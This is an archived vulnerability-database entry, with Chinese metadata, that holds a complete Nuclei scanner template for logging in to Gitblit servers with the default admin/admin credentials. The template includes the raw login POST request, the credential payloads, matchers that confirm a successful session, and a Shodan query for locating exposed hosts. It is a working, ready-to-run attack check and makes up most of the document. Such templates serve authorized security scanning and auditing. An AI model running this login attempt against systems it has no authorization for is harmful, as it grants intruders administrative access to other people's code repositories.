---
title: 'gitblit-default-login: Gitblit - Default Login'
cve: ''
severity: 高危
type: ''
vendor: gitblit
product: Gitblit
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gitblit/gitblit-default-login.yaml
biupoc_url: https://poc.biu.life/ti/U70C9xZY63sK2RMirkOJLIryZg6O2ENFQ3FeIeQqYNxo37IXkguqESEw5hl636V8DeKAOavV3B_RNXQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/gitblit/gitblit-default-login.yaml
- https://s4e.io/tools/gitblit-default-login-scanner
- http://www.gitblit.com/setup_go.html
- http://gitblit.com/setup_authentication.html
- https://www.gitblit.com/administration.html
- https://github.com/projectdiscovery/nuclei-templates
- http://gitblit.com/properties.html
---

# gitblit-default-login: Gitblit - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U70C9xZY63sK2RMirkOJLIryZg6O2ENFQ3FeIeQqYNxo37IXkguqESEw5hl636V8DeKAOavV3B_RNXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Gitblit
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Gitblit Default login credentials were discovered.

## PoC

```yaml
id: gitblit-default-login

info:
  name: Gitblit - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Gitblit Default login credentials were discovered.
  reference:
    - https://www.gitblit.com/administration.html
  classification:
    cpe: cpe:2.3:a:gitblit:gitblit:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: gitblit
    product: gitblit
    shodan-query: title:"Gitblit"
  tags: gitblit,default-login,vuln

http:
  - raw:
      - |
        POST /?wicket:interface=:0:userPanel:loginForm::IFormSubmitListener:: HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        wicket%3AbookmarkablePage=%3Acom.gitblit.wicket.pages.MyDashboardPage&id1_hf_0=&username={{username}}&password={{password}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: set_cookie
        words:
          - "JSESSIONID="
          - "Gitblit="
        condition: and

      - type: status
        status:
          - 302

      - type: dsl
        dsl:
          - "len(body) == 0"
# digest: 490a0046304402206087d032fcb9a67f97f8a37e0880a35fd6ff2131ea698e4317b919425ad1fc8c022030d8a0f451312584a3265db38615bbde29bb1b2e0b381b31ef73a86f5394cccf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gitblit-default-login-gitblit-default-login.yaml`](../../pocs/2025/2025_gitblit-default-login-gitblit-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gitblit/gitblit-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/gitblit/gitblit-default-login.yaml
- https://s4e.io/tools/gitblit-default-login-scanner
- http://www.gitblit.com/setup_go.html
- http://gitblit.com/setup_authentication.html
- https://www.gitblit.com/administration.html
- https://github.com/projectdiscovery/nuclei-templates
- http://gitblit.com/properties.html
